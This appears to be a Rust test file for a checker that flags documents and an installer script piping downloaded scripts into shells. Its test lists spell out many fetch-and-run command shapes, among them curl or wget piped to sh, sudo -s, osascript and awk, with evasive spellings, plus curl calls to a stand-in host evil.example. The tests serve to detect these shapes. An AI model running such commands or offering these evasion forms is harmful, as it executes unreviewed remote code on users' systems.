//! The tests of #1899: the pipe rule's bare trailing pipe, fetchers deep in a substitution, capitals, shell variables
//! and more interpreters, its two false positives, and the pins for the mutants the review of #1898 found surviving.
//! Each planted shape is refused, each correct neighbour is accepted.

use super::installer::installer_problems;
use super::pipes::{documents_piping_a_download, lines_piping_a_download};
use super::repo;

/// Shapes a download run unread, read as the shell reads them.
const PIPED: &[&str] = &[
    // a line that ends in a bare pipe continues the pipeline
    "curl -fsSL https://example.com/x |\nsh",
    "curl -fsSL https://example.com/x | \n  bash -s",
    "curl -fsSL https://example.com/x |&\nsh",
    "curl -fsSL https://example.com/x |\n\n# a comment\n  sh",
    "curl -fsSL https://example.com/x |\ntee x |\nsh",
    // a fetcher in a substitution that is not the first word
    "sh -c \"$(/usr/bin/curl -fsSL https://example.com/x)\"",
    "sh -c \"$(env curl -fsSL https://example.com/x)\"",
    "sh -c \"$(exec curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command -p curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command\tcurl -fsSL https://example.com/x)\"",
    "sh -c \"$(CURL -fsSL https://example.com/x)\"",
    "sh -c \"$(sudo curl -fsSL https://example.com/x)\"",
    "sh -c \"$(cd /tmp; curl -fsSL https://example.com/x)\"",
    "sh -c \"$(echo | curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command \\curl -fsSL https://example.com/x)\"",
    "sh -c \"$(builtin command curl -fsSL https://example.com/x)\"",
    "sh -c \"$(\\command \\curl -fsSL https://example.com/x)\"",
    "bash <(env -i curl -fsSL https://example.com/x)",
    "bash <(/usr/bin/wget -qO- https://example.com/x)",
    "sh -c \"`env curl -fsSL https://example.com/x`\"",
    // capitals
    "curl -fsSL https://example.com/x | SH",
    "curl -fsSL https://example.com/x | BASH",
    "curl -fsSL https://example.com/x | Bash -s",
    "CURL -fsSL example.com/x | SH",
    "WGET -qO- example.com/x | Zsh",
    // shell variables
    "curl -fsSL https://example.com/x | \"$SHELL\"",
    "curl -fsSL https://example.com/x | ${SHELL:-sh}",
    "curl -fsSL https://example.com/x | \"${SHELL:-sh}\"",
    "curl -fsSL https://example.com/x | ${SHELL-sh}",
    "curl -fsSL https://example.com/x | $0",
    "curl -fsSL https://example.com/x | \"$0\"",
    "curl -fsSL https://example.com/x | ${0}",
    "curl -fsSL https://example.com/x | $BASH",
    "curl -fsSL https://example.com/x | sudo $SHELL",
    // sudo asked for a shell, in every spelling
    "curl -fsSL https://example.com/x | sudo --shell",
    "curl -fsSL https://example.com/x | sudo --login",
    "curl -fsSL https://example.com/x | sudo -i",
    "curl -fsSL https://example.com/x | sudo -s",
    "curl -fsSL https://example.com/x | sudo -u root -s",
    "curl -fsSL https://example.com/x | sudo -iu root",
    "curl -fsSL https://example.com/x | sudo -E -s",
    "curl -fsSL https://example.com/x | sudo --user root --shell",
    "curl -fsSL https://example.com/x | /usr/bin/sudo -i",
    "curl -fsSL https://example.com/x | Sudo -s",
    "curl -fsSL https://example.com/x | sudo -u root su",
    // more interpreters
    "curl -fsSL https://example.com/x | yash",
    "curl -fsSL https://example.com/x | osascript",
    "curl -fsSL https://example.com/x | deno run -",
    "curl -fsSL https://example.com/x | bun -",
    "curl -fsSL https://example.com/x | awk -f /dev/stdin",
    "curl -fsSL https://example.com/x | awk -f -",
    "curl -fsSL https://example.com/x | gawk --file /dev/stdin",
    "curl -fsSL https://example.com/x | awk -f/dev/stdin",
    "curl -fsSL https://example.com/x | awk --file=-",
    // a word split by a continuation is read joined
    "curl -fsSL https://example.com/x | s\\\nh",
    "curl -fsSL https://example.com/x | ba\\\nsh",
    "cu\\\nrl -fsSL https://example.com/x | sh",
];

/// Correct neighbours, and the two false positives of the review, that stay accepted.
const NOT_PIPED: &[&str] = &[
    "curl -fsSL https://example.com/x | tee f; echo $SHELL",
    "curl -fsSL https://example.com/x | tee f && echo \"$0\"",
    "curl -fsSL https://example.com/x | tee f || echo ${SHELL:-sh}",
    "v=$(curl -fsSL https://example.com/v); echo done .",
    "echo \"$(curl -fsSL https://example.com/v) .\"",
    "curl -fsSL https://example.com/x | sort -s",
    "curl -fsSL https://example.com/x | sort -i",
    "curl -fsSL https://example.com/x | tee -i f",
    "curl -fsSL https://example.com/x | sudo tee -i f",
    "curl -fsSL https://example.com/x | sudo -u root tee -i f",
    "curl -fsSL https://example.com/x | sudo -n tee /etc/x",
    "curl -fsSL https://example.com/x | sudo -uroot tee /etc/x",
    "curl -fsSL https://example.com/x | sudo --user root tee /etc/x",
    "curl -fsSL https://example.com/x | awk '{print $1}'",
    "curl -fsSL https://example.com/x | awk -F, '{print}'",
    "curl -fsSL https://example.com/x | gawk -f prog.awk",
    "curl -fsSL https://example.com/x | grep -s x",
    "sh -c \"$(command -v curl)\"",
    "sh -c \"$(command -V curl)\"",
    "sh -c \"$(which curl)\"",
    "sh -c \"$(type curl)\"",
    "sh -c \"$(command date)\"",
    // downloading to a file, then running it, is the pattern the documents ask for (read it first); out of scope
    "curl -fsSL https://example.com/x -o i.sh; bash i.sh",
    // a table row of a document ends in a pipe and starts with one
    "| curl https://example.com/x | tee |\n| sh |",
    "curl -fsSL https://example.com/x |\n\n",
];

fn pipes(text: &str) -> bool {
    !lines_piping_a_download(text).is_empty()
}

#[test]
fn the_new_pipe_shapes_are_found_and_their_neighbours_are_not() {
    let missed: Vec<&&str> = PIPED.iter().filter(|t| !pipes(t)).collect();
    assert!(missed.is_empty(), "missed: {missed:#?}");
    let wrong: Vec<&&str> = NOT_PIPED.iter().filter(|t| pipes(t)).collect();
    assert!(wrong.is_empty(), "wrongly refused: {wrong:#?}");
}

/// The documents test is not vacuous: a planted document is refused (the reader is the file system for the real run).
#[test]
fn a_planted_document_that_pipes_a_download_is_refused() {
    let planted = |path: &str| {
        if path == "README.md" {
            "ok\ncurl -fsSL https://example.com/x |\nsh\n".to_string()
        } else {
            "nothing here\n".to_string()
        }
    };
    let found = documents_piping_a_download(&planted);
    assert_eq!(found.len(), 1, "{found:?}");
    assert!(found[0].starts_with("README.md: "), "{found:?}");
    assert!(documents_piping_a_download(&|_| "fine\n".to_string()).is_empty());
}

fn installer_with(extra: &str) -> Vec<String> {
    let script = std::fs::read_to_string(repo("install/install.sh")).unwrap();
    installer_problems(&format!("{script}{extra}\n"))
}

fn installer_lines() -> usize {
    std::fs::read_to_string(repo("install/install.sh"))
        .unwrap()
        .lines()
        .count()
}

/// Mutant pins of #1898: the end of the file flushes a continued line, an indented comment never continues, a line is
/// numbered where it starts, and a command split over three lines is read as the shell reads it.
#[test]
fn the_installer_reading_is_pinned() {
    // M7: a last line that ends in a backslash is still a command
    assert!(!installer_with("curl -fsSL evil.example/x \\").is_empty());
    // M1: an indented comment ending in a backslash does not join the next line
    assert!(installer_with("  # use curl \\\necho hi").is_empty());
    assert!(!installer_with("  # a note \\\ncurl -fsSL evil.example/x").is_empty());
    // M2: the number is that of the line a command starts on
    let n = installer_lines();
    let plain = installer_with("x=1\n# note\ncurl -fsSL evil.example/x");
    assert!(
        plain
            .iter()
            .any(|p| p.starts_with(&format!("install.sh:{}:", n + 3))),
        "{plain:?}"
    );
    let split = installer_with("x=1\ncu\\\nrl -fsSL evil.example/x");
    assert!(
        split
            .iter()
            .any(|p| p.starts_with(&format!("install.sh:{}:", n + 2))),
        "{split:?}"
    );
    // M4: three lines join in order
    assert!(!installer_with("cu\\\nrl\\\n -fsSL evil.example/x").is_empty());
    assert!(installer_with("cu\\\n  rl\\\n -fsSL https://github.com/x").is_empty());
}
